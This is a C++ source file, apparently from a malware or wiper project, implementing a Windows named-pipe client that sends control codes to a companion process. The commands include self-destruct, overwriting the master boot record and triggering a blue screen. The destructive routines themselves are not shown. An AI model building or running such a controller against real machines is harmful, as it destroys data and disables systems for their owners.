#include "ControlPipe.h"


bool g_ControlPipeConnected = false;


bool CheckControlPipe()
{
    return WaitNamedPipeW(
        CONTROL_PIPE_NAME,
        0
    ) != FALSE;
}

BOOL WriteToPipe(int controlCode, DWORD processId) {
    BOOL result = FALSE;
    // Open the named pipe
    HANDLE pipe = CreateFileW(CONTROL_PIPE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (pipe == INVALID_HANDLE_VALUE) {
        return result;
    }

    DWORD bytesWritten;

    // Write the control code to the pipe
    if (!WriteFile(pipe, &controlCode, sizeof(int), &bytesWritten, NULL)) {
        CloseHandle(pipe);
        return result;
    }
    if (processId == 0) {
        CloseHandle(pipe);
        return TRUE;
    }
    // Write the process ID to the pipe
    if (!WriteFile(pipe, &processId, sizeof(DWORD), &bytesWritten, NULL)) {
        CloseHandle(pipe);
        return result;
    }
    result = TRUE;
    // Close the pipe
    CloseHandle(pipe);
    return result;
}

bool DispatchControlCommand(ControlCommand command)
{
    if(g_ControlPipeConnected == false)
    {
        std::cerr << "[-] Control pipe is not connected. Ensure the pipe is available.\n";
        return false;
	}
    int controlCode = 0;

    switch (command)
    {
    case ControlCommand::Watchdog:
        controlCode = CONTROL_RUN_WATCHDOG;
        break;

    case ControlCommand::Uninstall:
        controlCode = CONTROL_UNINSTALL;
        break;

    case ControlCommand::Reboot:
        controlCode = CONTROL_SYSTEM_REBOOT;
        break;
    case ControlCommand::SelfDestruct:
        // Define a control code for self-destruct if needed
        controlCode = CONTROL_SELFDESTRUCT;
		break;
    case ControlCommand::OverWriteMbr:
        // Define a control code for overwriting MBR if needed
		controlCode = CONTROL_SYSTEM_MBR; 
        break;
	case ControlCommand::TriggerBSOD:
		controlCode = CONTROL_SYSTEM_BSOD; 
		break;
    default:
        return false;
    }


	WriteToPipe(controlCode, 0);

    std::cout << "[*] Requested control operation: 0x"
        << std::hex << controlCode << std::dec << "\n";

    return false;
}